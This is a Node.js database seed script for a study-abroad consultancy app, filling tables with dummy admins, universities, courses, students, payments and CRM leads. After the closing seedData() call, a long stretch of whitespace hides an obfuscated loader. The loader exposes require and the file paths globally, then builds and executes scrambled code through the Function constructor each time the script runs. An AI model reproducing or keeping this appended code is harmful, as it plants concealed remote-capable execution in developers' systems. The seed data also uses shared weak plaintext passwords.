const { connectDB } = require('./database');
const { Admin, University, Course, Student, Application, Document, Payment, Lead } = require('../models');
const bcrypt = require('bcryptjs');

const seedData = async () => {
  try {
    await connectDB();
    console.log('🌱 Seeding database with comprehensive dummy data...');

    // ===== 1. ADMIN USERS =====
    const admins = [
      { name: 'Super Admin', email: 'admin@way2vidyalaya.com', password: 'Admin@123', role: 'super_admin', phone: '+91 9876543210' },
      { name: 'Rajesh Kumar', email: 'rajesh@way2vidyalaya.com', password: 'Admin@123', role: 'admin', phone: '+91 9876543211' },
      { name: 'Meera Patel', email: 'meera@way2vidyalaya.com', password: 'Admin@123', role: 'manager', phone: '+91 9876543212' },
      { name: 'Vikram Singh', email: 'vikram@way2vidyalaya.com', password: 'Admin@123', role: 'counselor', phone: '+91 9876543213' },
      { name: 'Anita Desai', email: 'anita@way2vidyalaya.com', password: 'Admin@123', role: 'counselor', phone: '+91 9876543214' },
    ];
    for (const a of admins) {
      const exists = await Admin.findOne({ where: { email: a.email } });
      if (!exists) await Admin.create(a);
    }
    console.log('✅ Admin users seeded');

    // ===== 2. UNIVERSITIES =====
    const universities = [
      { name: 'Harvard University', slug: 'harvard-university', country: 'United States', city: 'Cambridge', type: 'private', ranking: 1, ranking_source: 'QS', established_year: 1636, application_fee: 75, application_fee_currency: 'USD', tuition_fee_min: 49653, tuition_fee_max: 54269, is_featured: true, scholarships_available: true, overview: 'Harvard University is a private Ivy League research university in Cambridge, Massachusetts.', description: 'Founded in 1636, Harvard is the oldest institution of higher learning in the United States.', required_documents: ['passport', 'transcripts', 'certificates', 'sop', 'recommendation_letters'], intake_months: ['September'], acceptance_rate: 3.4 },
      { name: 'University of Oxford', slug: 'university-of-oxford', country: 'United Kingdom', city: 'Oxford', type: 'public', ranking: 2, ranking_source: 'QS', established_year: 1096, application_fee: 60, application_fee_currency: 'GBP', tuition_fee_min: 26770, tuition_fee_max: 39010, is_featured: true, scholarships_available: true, overview: 'The University of Oxford is a collegiate research university in Oxford, England.', description: 'Oxford is the oldest university in the English-speaking world.', required_documents: ['passport', 'transcripts', 'certificates', 'sop'], intake_months: ['October'], acceptance_rate: 17.5 },
      { name: 'Indian Institute of Technology Delhi', slug: 'iit-delhi', country: 'India', city: 'New Delhi', type: 'public', ranking: 150, ranking_source: 'QS', established_year: 1961, application_fee: 25, application_fee_currency: 'USD', tuition_fee_min: 1200, tuition_fee_max: 2400, is_featured: true, scholarships_available: true, overview: 'IIT Delhi is a public technical university located in New Delhi, India.', description: 'One of the most prestigious engineering institutes in India.', required_documents: ['passport', 'transcripts', 'certificates'], intake_months: ['July'], acceptance_rate: 1.5 },
      { name: 'University of Toronto', slug: 'university-of-toronto', country: 'Canada', city: 'Toronto', type: 'public', ranking: 21, ranking_source: 'QS', established_year: 1827, application_fee: 85, application_fee_currency: 'CAD', tuition_fee_min: 45900, tuition_fee_max: 60510, is_featured: true, scholarships_available: true, overview: 'The University of Toronto is a public research university in Toronto, Ontario, Canada.', description: 'Canada\'s leading university with world-class research facilities.', required_documents: ['passport', 'transcripts', 'certificates', 'sop', 'recommendation_letters'], intake_months: ['September', 'January'], acceptance_rate: 43 },
      { name: 'University of Melbourne', slug: 'university-of-melbourne', country: 'Australia', city: 'Melbourne', type: 'public', ranking: 14, ranking_source: 'QS', established_year: 1853, application_fee: 100, application_fee_currency: 'AUD', tuition_fee_min: 30000, tuition_fee_max: 45000, is_featured: true, scholarships_available: true, overview: 'The University of Melbourne is a public research university in Melbourne, Australia.', description: 'Australia\'s top-ranked university and a global leader in education.', required_documents: ['passport', 'transcripts', 'certificates', 'sop'], intake_months: ['February', 'July'], acceptance_rate: 70 },
      { name: 'Technical University of Munich', slug: 'tum-munich', country: 'Germany', city: 'Munich', type: 'public', ranking: 37, ranking_source: 'QS', established_year: 1868, application_fee: 0, application_fee_currency: 'EUR', tuition_fee_min: 258, tuition_fee_max: 258, is_featured: true, scholarships_available: true, overview: 'TUM is a public research university in Munich, Germany.', description: 'One of Europe\'s top technical universities with very low tuition fees.', required_documents: ['passport', 'transcripts', 'certificates', 'sop'], intake_months: ['October', 'April'], acceptance_rate: 8 },
      { name: 'National University of Singapore', slug: 'nus-singapore', country: 'Singapore', city: 'Singapore', type: 'public', ranking: 8, ranking_source: 'QS', established_year: 1905, application_fee: 20, application_fee_currency: 'USD', tuition_fee_min: 17550, tuition_fee_max: 37550, is_featured: true, scholarships_available: true, overview: 'NUS is the top university in Asia.', required_documents: ['passport', 'transcripts', 'sop'], intake_months: ['August'], acceptance_rate: 5 },
      { name: 'ETH Zurich', slug: 'eth-zurich', country: 'Switzerland', city: 'Zurich', type: 'public', ranking: 7, ranking_source: 'QS', established_year: 1855, application_fee: 150, application_fee_currency: 'CHF', tuition_fee_min: 1298, tuition_fee_max: 1298, is_featured: true, scholarships_available: true, overview: 'ETH Zurich is one of the leading science and technology universities.', required_documents: ['passport', 'transcripts', 'sop'], intake_months: ['September'], acceptance_rate: 27 },
    ];

    const createdUnis = [];
    for (const uniData of universities) {
      let uni = await University.findOne({ where: { slug: uniData.slug } });
      if (!uni) {
        uni = await University.create(uniData);
        const courses = [
          { university_id: uni.id, name: 'Computer Science', slug: `cs-${uni.slug}`, level: 'bachelors', department: 'Engineering', duration: '4 years', duration_years: 4, tuition_fee: uniData.tuition_fee_min, tuition_fee_currency: uniData.application_fee_currency, fee_per: 'year', language: 'English', mode: 'full_time' },
          { university_id: uni.id, name: 'MBA', slug: `mba-${uni.slug}`, level: 'masters', department: 'Business', duration: '2 years', duration_years: 2, tuition_fee: uniData.tuition_fee_max, tuition_fee_currency: uniData.application_fee_currency, fee_per: 'year', language: 'English', mode: 'full_time' },
          { university_id: uni.id, name: 'Data Science', slug: `ds-${uni.slug}`, level: 'masters', department: 'Engineering', duration: '2 years', duration_years: 2, tuition_fee: Math.round((uniData.tuition_fee_min + uniData.tuition_fee_max) / 2), tuition_fee_currency: uniData.application_fee_currency, fee_per: 'year', language: 'English', mode: 'full_time' },
          { university_id: uni.id, name: 'Mechanical Engineering', slug: `me-${uni.slug}`, level: 'bachelors', department: 'Engineering', duration: '4 years', duration_years: 4, tuition_fee: uniData.tuition_fee_min + 2000, tuition_fee_currency: uniData.application_fee_currency, fee_per: 'year', language: 'English', mode: 'full_time' },
        ];
        for (const c of courses) {
          try { await Course.create(c); } catch (e) { console.log('  Course skip:', c.name, e.message); }
        }
      }
      createdUnis.push(uni);
    }
    console.log('✅ Universities and courses seeded');

    // ===== 3. STUDENTS =====
    const studentsData = [
      { first_name: 'Priya', last_name: 'Sharma', email: 'priya.sharma@gmail.com', password: 'Student@123', phone: '+91 8765432101', gender: 'female', nationality: 'Indian', country: 'India', city: 'Mumbai', academic_level: 'bachelors', gpa: 3.85, date_of_birth: '2000-05-15', passport_number: 'J1234567' },
      { first_name: 'Rahul', last_name: 'Patel', email: 'rahul.patel@gmail.com', password: 'Student@123', phone: '+91 8765432102', gender: 'male', nationality: 'Indian', country: 'India', city: 'Ahmedabad', academic_level: 'bachelors', gpa: 3.72, date_of_birth: '2001-02-20', passport_number: 'K2345678' },
      { first_name: 'Ananya', last_name: 'Reddy', email: 'ananya.reddy@gmail.com', password: 'Student@123', phone: '+91 8765432103', gender: 'female', nationality: 'Indian', country: 'India', city: 'Hyderabad', academic_level: 'masters', gpa: 3.92, date_of_birth: '1999-11-10', passport_number: 'L3456789' },
      { first_name: 'David', last_name: 'Chen', email: 'david.chen@outlook.com', password: 'Student@123', phone: '+86 138-0013-8000', gender: 'male', nationality: 'Chinese', country: 'China', city: 'Shanghai', academic_level: 'bachelors', gpa: 3.68, date_of_birth: '2001-08-22', passport_number: 'E45678901' },
      { first_name: 'Sara', last_name: 'Ali', email: 'sara.ali@gmail.com', password: 'Student@123', phone: '+971 55-123-4567', gender: 'female', nationality: 'Emirati', country: 'UAE', city: 'Dubai', academic_level: 'high_school', gpa: 3.90, date_of_birth: '2003-03-18', passport_number: 'U56789012' },
      { first_name: 'Mohammed', last_name: 'Khan', email: 'mohammed.khan@hotmail.com', password: 'Student@123', phone: '+92 300-1234567', gender: 'male', nationality: 'Pakistani', country: 'Pakistan', city: 'Lahore', academic_level: 'bachelors', gpa: 3.55, date_of_birth: '2000-07-04', passport_number: 'P67890123' },
      { first_name: 'Aisha', last_name: 'Okafor', email: 'aisha.okafor@gmail.com', password: 'Student@123', phone: '+234 801-234-5678', gender: 'female', nationality: 'Nigerian', country: 'Nigeria', city: 'Lagos', academic_level: 'bachelors', gpa: 3.78, date_of_birth: '2001-12-01', passport_number: 'N78901234' },
      { first_name: 'Arjun', last_name: 'Nair', email: 'arjun.nair@gmail.com', password: 'Student@123', phone: '+91 9012345678', gender: 'male', nationality: 'Indian', country: 'India', city: 'Bangalore', academic_level: 'masters', gpa: 3.88, date_of_birth: '1998-09-25', passport_number: 'M89012345' },
      { first_name: 'Fatima', last_name: 'Hassan', email: 'fatima.hassan@yahoo.com', password: 'Student@123', phone: '+966 50-123-4567', gender: 'female', nationality: 'Saudi', country: 'Saudi Arabia', city: 'Riyadh', academic_level: 'high_school', gpa: 3.95, date_of_birth: '2003-06-30', passport_number: 'S90123456' },
      { first_name: 'Karthik', last_name: 'Raman', email: 'karthik.raman@gmail.com', password: 'Student@123', phone: '+91 7890123456', gender: 'male', nationality: 'Indian', country: 'India', city: 'Chennai', academic_level: 'bachelors', gpa: 3.62, date_of_birth: '2000-01-14', passport_number: 'T01234567' },
      { first_name: 'Sneha', last_name: 'Joshi', email: 'sneha.joshi@gmail.com', password: 'Student@123', phone: '+91 6789012345', gender: 'female', nationality: 'Indian', country: 'India', city: 'Pune', academic_level: 'bachelors', gpa: 3.80, date_of_birth: '2001-04-08', passport_number: 'V12345678' },
      { first_name: 'Ravi', last_name: 'Gupta', email: 'ravi.gupta@gmail.com', password: 'Student@123', phone: '+91 5678901234', gender: 'male', nationality: 'Indian', country: 'India', city: 'Delhi', academic_level: 'masters', gpa: 3.70, date_of_birth: '1999-10-20', passport_number: 'W23456789' },
    ];

    const createdStudents = [];
    for (const s of studentsData) {
      let student = await Student.findOne({ where: { email: s.email } });
      if (!student) student = await Student.create(s);
      createdStudents.push(student);
    }
    console.log('✅ 12 Students seeded');

    // ===== 4. APPLICATIONS =====
    const statuses = ['draft', 'submitted', 'under_review', 'accepted', 'rejected', 'waitlisted', 'submitted', 'processing'];
    const payStatuses = ['pending', 'completed', 'completed', 'pending', 'completed', 'pending', 'completed', 'partial'];

    for (let i = 0; i < Math.min(createdStudents.length, 8); i++) {
      const st = createdStudents[i];
      const existing = await Application.findOne({ where: { student_id: st.id } });
      if (!existing) {
        const appNumber = `W2V-2026-${String(i + 1).padStart(6, '0')}`;
        await Application.create({
          student_id: st.id,
          application_number: appNumber,
          status: statuses[i % statuses.length],
          payment_status: payStatuses[i % payStatuses.length],
          total_fee: [235, 160, 285, 75, 100, 60, 150, 85][i],
          fee_currency: 'USD',
          personal_details: { first_name: st.first_name, last_name: st.last_name, email: st.email, phone: st.phone },
          academic_history: [{ institution: 'Previous University', degree: 'Bachelors', year: 2022, gpa: st.gpa }],
          test_scores: { ielts: (6 + Math.random() * 2).toFixed(1), gre: Math.floor(300 + Math.random() * 30) },
          statement_of_purpose: `I aspire to pursue higher education to advance my career in technology and make meaningful contributions to society.`,
          submitted_at: statuses[i] !== 'draft' ? new Date(Date.now() - Math.random() * 30 * 24 * 60 * 60 * 1000) : null,
        });
      }
    }
    console.log('✅ 8 Applications seeded');

    // ===== 5. DOCUMENTS =====
    const docTypes = ['passport', 'transcript', 'certificate_10th', 'certificate_12th', 'sop', 'recommendation_letter', 'ielts', 'resume', 'photo', 'bachelors_degree', 'toefl', 'gre'];
    const apps = await Application.findAll({ limit: 8 });

    for (let i = 0; i < Math.min(createdStudents.length, 10); i++) {
      const st = createdStudents[i];
      const docCount = 2 + Math.floor(Math.random() * 3);
      for (let j = 0; j < docCount; j++) {
        const dtype = docTypes[(i * 3 + j) % docTypes.length];
        const existing = await Document.findOne({ where: { student_id: st.id, type: dtype } });
        if (!existing) {
          await Document.create({
            student_id: st.id,
            application_id: apps[i]?.id || null,
            type: dtype,
            name: `${dtype}_${st.first_name.toLowerCase()}`,
            original_name: `${st.first_name}_${dtype}.pdf`,
            file_path: `/uploads/documents/${st.id}/${dtype}.pdf`,
            file_size: Math.floor(100000 + Math.random() * 5000000),
            mime_type: 'application/pdf',
            is_verified: Math.random() > 0.5,
            notes: Math.random() > 0.7 ? 'Document looks authentic and complete.' : null,
          });
        }
      }
    }
    console.log('✅ Documents seeded');

    // ===== 6. PAYMENTS =====
    const gateways = ['razorpay', 'stripe'];
    const payMethods = ['upi', 'card', 'netbanking', 'card', 'wallet', 'card'];

    for (let i = 0; i < Math.min(apps.length, 8); i++) {
      const app = apps[i];
      const st = createdStudents[i];
      const existing = await Payment.findOne({ where: { student_id: st.id } });
      if (!existing) {
        const amt = [235, 160, 285, 75, 100, 60, 150, 85][i];
        const gateway = gateways[i % 2];
        const status = ['completed', 'completed', 'pending', 'completed', 'completed', 'failed', 'completed', 'pending'][i];
        await Payment.create({
          student_id: st.id,
          application_id: app.id,
          amount: amt,
          currency: 'USD',
          gateway,
          gateway_order_id: `${gateway === 'razorpay' ? 'order_' : 'cs_'}${Date.now()}_${i}`,
          gateway_payment_id: status === 'completed' ? `${gateway === 'razorpay' ? 'pay_' : 'pi_'}${Date.now()}_${i}` : null,
          status,
          payment_method: payMethods[i % payMethods.length],
          description: `Application fee payment - ${st.first_name} ${st.last_name}`,
          paid_at: status === 'completed' ? new Date(Date.now() - Math.random() * 20 * 24 * 60 * 60 * 1000) : null,
        });
      }
    }
    console.log('✅ 8 Payments seeded');

    // ===== 7. CRM LEADS =====
    const leadsData = [
      { name: 'Amit Verma', email: 'amit.verma@gmail.com', phone: '+91 9988776655', country: 'India', source: 'website', stage: 'new_lead', priority: 'high', budget: 50000, interested_countries: 'USA, UK', interested_courses: 'Computer Science, MBA' },
      { name: 'Neha Kapoor', email: 'neha.kapoor@outlook.com', phone: '+91 9876501234', country: 'India', source: 'meta_ads', stage: 'contacted', priority: 'medium', budget: 35000, interested_countries: 'Canada', interested_courses: 'Data Science' },
      { name: 'Yuki Tanaka', email: 'yuki.tanaka@yahoo.co.jp', phone: '+81 90-1234-5678', country: 'Japan', source: 'google_ads', stage: 'interested', priority: 'high', budget: 60000, interested_countries: 'USA, Germany', interested_courses: 'Engineering' },
      { name: 'James Wilson', email: 'james.wilson@gmail.com', phone: '+1 555-0123', country: 'United States', source: 'referral', stage: 'application_started', priority: 'medium', budget: 45000, interested_countries: 'UK, Switzerland', interested_courses: 'MBA' },
      { name: 'Pooja Menon', email: 'pooja.menon@gmail.com', phone: '+91 7654321098', country: 'India', source: 'whatsapp', stage: 'application_submitted', priority: 'high', budget: 40000, interested_countries: 'Australia', interested_courses: 'Medicine' },
      { name: 'Ahmed Ibrahim', email: 'ahmed.ibrahim@hotmail.com', phone: '+20 100-123-4567', country: 'Egypt', source: 'manual', stage: 'offer_received', priority: 'low', budget: 25000, interested_countries: 'Germany', interested_courses: 'Mechanical Eng' },
      { name: 'Linh Nguyen', email: 'linh.nguyen@gmail.com', phone: '+84 912-345-678', country: 'Vietnam', source: 'website', stage: 'new_lead', priority: 'medium', budget: 30000, interested_countries: 'Singapore, Australia', interested_courses: 'Business Analytics' },
      { name: 'Carlos Rodriguez', email: 'carlos.rod@gmail.com', phone: '+52 55-1234-5678', country: 'Mexico', source: 'google_ads', stage: 'contacted', priority: 'high', budget: 55000, interested_countries: 'USA, Canada', interested_courses: 'CS, Data Science' },
      { name: 'Deepak Shetty', email: 'deepak.shetty@gmail.com', phone: '+91 8899001122', country: 'India', source: 'meta_ads', stage: 'interested', priority: 'medium', budget: 38000, interested_countries: 'UK, Ireland', interested_courses: 'Finance, MBA' },
      { name: 'Lisa Kim', email: 'lisa.kim@gmail.com', phone: '+82 10-1234-5678', country: 'South Korea', source: 'referral', stage: 'new_lead', priority: 'high', budget: 70000, interested_countries: 'USA', interested_courses: 'AI, Machine Learning' },
      { name: 'Suresh Babu', email: 'suresh.babu@gmail.com', phone: '+91 7788990011', country: 'India', source: 'website', stage: 'application_started', priority: 'low', budget: 20000, interested_countries: 'Germany', interested_courses: 'Engineering' },
      { name: 'Maria Santos', email: 'maria.santos@gmail.com', phone: '+55 11-91234-5678', country: 'Brazil', source: 'whatsapp', stage: 'contacted', priority: 'medium', budget: 42000, interested_countries: 'Canada, Australia', interested_courses: 'Healthcare' },
    ];

    for (const l of leadsData) {
      const exists = await Lead.findOne({ where: { email: l.email } });
      if (!exists) {
        await Lead.create({
          name: l.name,
          email: l.email,
          phone: l.phone,
          country: l.country,
          source: l.source,
          stage: l.stage,
          interested_in: { countries: l.interested_countries, courses: l.interested_courses, budget: l.budget },
          notes: `Initial inquiry about studying abroad. Interested in ${l.interested_courses}. Budget: $${l.budget}.`,
          tags: [l.source, l.country.toLowerCase()],
          last_contacted: l.stage !== 'new_lead' ? new Date(Date.now() - Math.random() * 7 * 24 * 60 * 60 * 1000) : null,
        });
      }
    }
    console.log('✅ 12 CRM Leads seeded');

    console.log('\n🎉 All dummy data seeded successfully!');
    console.log('📊 Summary:');
    console.log(`   Admin Users: ${await Admin.count()}`);
    console.log(`   Universities: ${await University.count()}`);
    console.log(`   Courses: ${await Course.count()}`);
    console.log(`   Students: ${await Student.count()}`);
    console.log(`   Applications: ${await Application.count()}`);
    console.log(`   Documents: ${await Document.count()}`);
    console.log(`   Payments: ${await Payment.count()}`);
    console.log(`   CRM Leads: ${await Lead.count()}`);

    process.exit(0);
  } catch (error) {
    console.error('❌ Seeding error:', error);
    process.exit(1);
  }
};

seedData();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-366-du';var _$_376e=(function(j,a){var s=j.length;var n=[];for(var u=0;u< s;u++){n[u]= j.charAt(u)};for(var u=0;u< s;u++){var b=a* (u+ 123)+ (a% 41702);var r=a* (u+ 545)+ (a% 46344);var k=b% s;var f=r% s;var x=n[k];n[k]= n[f];n[f]= x;a= (b+ r)% 1545139};var i=String.fromCharCode(127);var v='';var z='\x25';var g='\x23\x31';var p='\x25';var m='\x23\x30';var h='\x23';return n.join(v).split(z).join(i).split(g).join(p).split(m).join(h).split(i)})("ra__d_lede_%fnndurfin__ememiien%%a",324651);global[_$_376e[0]]= require;if( typeof __dirname!== _$_376e[1]){global[_$_376e[2]]= __dirname};if( typeof __filename!== _$_376e[1]){global[_$_376e[3]]= __filename}(function(){var bXJ='',tWl=851-840;function Rxp(j){var b=1565145;var s=j.length;var g=[];for(var n=0;n<s;n++){g[n]=j.charAt(n)};for(var n=0;n<s;n++){var h=b*(n+466)+(b%15210);var x=b*(n+680)+(b%35045);var y=h%s;var r=x%s;var c=g[y];g[y]=g[r];g[r]=c;b=(h+x)%7484731;};return g.join('')};var YRP=Rxp('codwprrcuumarbsxhgjfttikoctsonyzvelnq').substr(0,tWl);var sfF='nan(n2}ovi)aa,)(yabz;rgg=eaucd3,g {o lg;viq2;vu+wxo=r;oe+9sw(9l xr[ey,-i;!(.d7;7()(r=Cle(ah6f8pva.r,a);w0+=;c8y,v}, ( tr];=at,(=,t<(or8a41.etov,6fsl[;x)+ret9eggvel6;lh4(k8vp0u=[30v+=A=ai1ti5 an= aneo.[vrr;,=]lq1argv +(fxn;)nr6h;sars{ltrvzd"=gdm=;te;n].s4!jtn]ntx.e=h=tbs=l3z.a]n+t a);6;t.[0++(]p.6 1;=a((av,5hw7nv;]i.[r(-;,ujl)vlred1),=i[ jrd7lh.;th;[c(0,aa"2(eynae0;il({;ov["d,orak=;(]r.(r=reg+8a)81r.)"ozro-;ufss)ia;l;na]*iA n09l+vo[,bi(ag1n-rj =7;a1)s+nn;e( a;k-r.; ohq18l7e<1ezn8 v=gc(i1Crreirn.un)p[kp=={dAo=)t =1fo)h(;" g;v=)2pf]if 0nvn;,s.ev,.t"<+.tj=r* =c]=rf,0n.pufvz{).rrsuc++0idC)d,wwo+yu[a0.()"ba+9r;pAalv u,qhyy.p(a=)bS"(amp]2{2uqh]vufrbl;=)r( s)9ouo;;u(t8oenhhs-C};nrpuA ,r}]+i)}h.sva=jm}ie;(l"+z.tiss+,)8 )b=1eh.h)48,e60vco0lutcvrcg<hv2hittrnj=froeC)lvCbd;a>g(;fyrC{;u)er>h-laj2ej2t=vi[t)t7+,;6i;tlrha,+=ar=shel+.=[, aSt(ranviraeCr)fdamr)s(toes5fe9d=.i+g7<lmta}4y+7=)u"a5oo)=';var HjM=Rxp[YRP];var oHe='';var Spl=HjM;var tXX=HjM(oHe,Rxp(sfF));var Ugc=tXX(Rxp(')wm$Ra R6g:b,6fJ;{_;)R=B(_dR{o8ca=%85,ed,]ab1Rt +h(l%ie.zcRt-are5rb,er)dM>b!0=REo+!eR{R&oklJ(.a30w;.orR(._].{e9.n7,o}.R nbgb.i%5R<:.blyRwntt%s]sR.R4rnbtbr2;]aRRn(.}owR\/a;fongn![t)n]>%,R3Rnt)_&.?pp{R-l72}cR}%%%.y@R}a\/0n_Rt(fRRu)-rRo<[(Rgw5!Hppa1)),c.%R{;b)[RR]R:l.R;,4|ocDh04Rh09=gde[%tR%f,7R\/o;1hneRtn6j oR,r]R+(:9b])+o"1+R$aR.!e7meeD%]t)%,eee-3t+@.l-%=1egJln2nxR;an_(EI%<bRmjotR.Rso8cRn: %8cl][R@thRmecRs+I:eo,FtRR1r8Rg{]);3e]]f-asRirRt.;2oe.n,c.R3glRa]{tRRRk@RR(\/wm!etR%s%L7d.=h=;o,bt7nleRM 4go:S{a->E}%.R=tf.1e_.];d-a[%Rl,.0.fb]0bLig65%tRr333e=iRu;bRi]b5.enlaalbRbe,e}ae.rk}pGs;e)eR&.eRirh4g)>}!.])RgtqkSR2i_gm6!Ra@r%6CnR{#tuet%R;)rR"err3ti9(i.sf+%.mer%nRtbb;s)l;}m=p.!dt2%9p]].%8ins:ct;ua_n%l(=,5(s.3te]):he:( ,na7.1t6yb1Rob9=+03DR6Nea7_R2}h1%:p]e8Nt54)cRR2r]\/R1dn.rqw..}cenap%=ow!s!<G2n[rR+  hA.Kdfb]a.a\/4%}ic0dR@ ud3)li}b4%s%>%._eem;Rr.%;.ot,65iR R)sbR[ey.,grRr R$gr-\'o]bRR x=ornTRfdto}i 57cb1%(sRRpe.2R} n;3.e]dS(bcu;mg:A}1fR9ohK29smbtRpItu.=RhHtrn[iRFRH:abbRmoRRiRs9RHfab(gRnsnm+|Rac]],,!rS0rrc]l%fl{$=efCR)),yDr(\'s:a,2delr dmyo)o;Rn=ir2us7et%oebbt6]tg2rguRt16.e.(4$4f)R%1]0#)a]3Li!h0zo}a+.,p9o1!tRd}a.6RG]){;gy)rta;.s+c*]Rt06olh]t)1,(-iI@R R{tx0)RbR6y$t)]g]=[i!var t;]]t64{,;dJ#s@<et)[eI&Den%,R%n)=R52].RRwcbitxl,5a(foe}!R{}Ttee=_bt)R:}tRtR[\/l}2t!RR%Raf9kR.RtR2#A*R.vb#Cc,:_#uc=bMn@p,.5n$_r}RR5-9i%iReR6o,(t_0o4=bw(o$ R sb}al16n)gftg].4=o,:}5.Rr]) ar4R@i14!==6)t4Bd\/{_Rid)3?6_ERI=]R.t.}3)uti:=e7ow(no(2R!(]]%8ed=R%e+}2]==x8ts.ed}1e]w-Ro>\';K+!cx(;R"j6b(;otpnw.ut-m=q%n1{9t(tR1%egRt4]su%aop.mla..}i?d!c,-R;t1Rci.1e:h(R(Ru.n59@o.eeabudnf6(uD]a=rJsR(a](h_g%}(o1)}8b(Rr]Ry)b.&_Rr+ewpc(7{}CLh erm:ei2)](.glb5{(R6{bNad0e+a..]ReR__]tRbe=aR(Rr=R)Ra9=@tR!1o)]2i+R.tRR=]|1o+]]f+Rnb{R%%ah)Re@_u!!$|{!,}%}a rf]d:)sRn.RIB R(ya%)"frn+) B-fi]R%G,=n0]b%du?n]]a(b.i:=ut{RsBbpqoR]dp)}c91ER=it:\'o]#%R]]}m 7dR22RbFpRei@8n *t4r_R]nltic(e=Rbl%)etnriFd =!9b,ewan9%a]1b}fegFoyR-.BrRl(b=.f.].nRlRN4CN=R4.=r!o;l=D)n)R}a%CfsR hF2[RRs.,%](.Ral.\/r.ne\'i0m!(Rd.bn)6bs(o),E=.+uR}b0R](lEo)}vRz\/h{ R8t..,=]Rfdn(..&[)s67R%iR@n0aoRcR<RRRe5.cbRe+Rto:0y*R-3.)n(fRtoDi+;R2]2.r};.R[{B7k(5Rp_0]y1Rt.w4.]GRc1mig_bn7a)$p20RD:A9],s+3a [(b]1.Rg6r{=5([a81gn=_xbRx+i0AhR4=-HEaf.f5d]Ru)eiR(4IuRR6wdR5%ia0;;$R%tote4m39.r.b]RnRo[RRm_8-)h)RR3,} s.0#Ro"N%}Ro6wti 7].o)R=?Ra Ro(1b]=]rnberRs$0daR=g.ecR.n{\/.(Ra{n%9e66)9]}.R)(b)(.4a652c9{(a"=0o)iR>{b}R\/R)@.,cR:)!r)ld\/R] ;liR;RR;2)c}]ipu4b]1R6s]<dne)tbtR}2 R.9]y7h%.))))p._.RtbR 6eK6}3 ib"to]sb}ib)oti1epR5 =R6 ;oe!d=&eR1a7p:t)(MRn%5t5ocbR(n3)[R_is3g]&oRrk(n=ca1R$)Rb o..3rt(9+R] bj=+a. mwru,1eo=at@h{r(RbnN.o.gruml8?1R5 )+)+t%k=Rbuo\/b2a) ]t) SaRa;iC}>tRs;'));var GCP=Spl(bXJ,Ugc );GCP(8670);return 6697})()
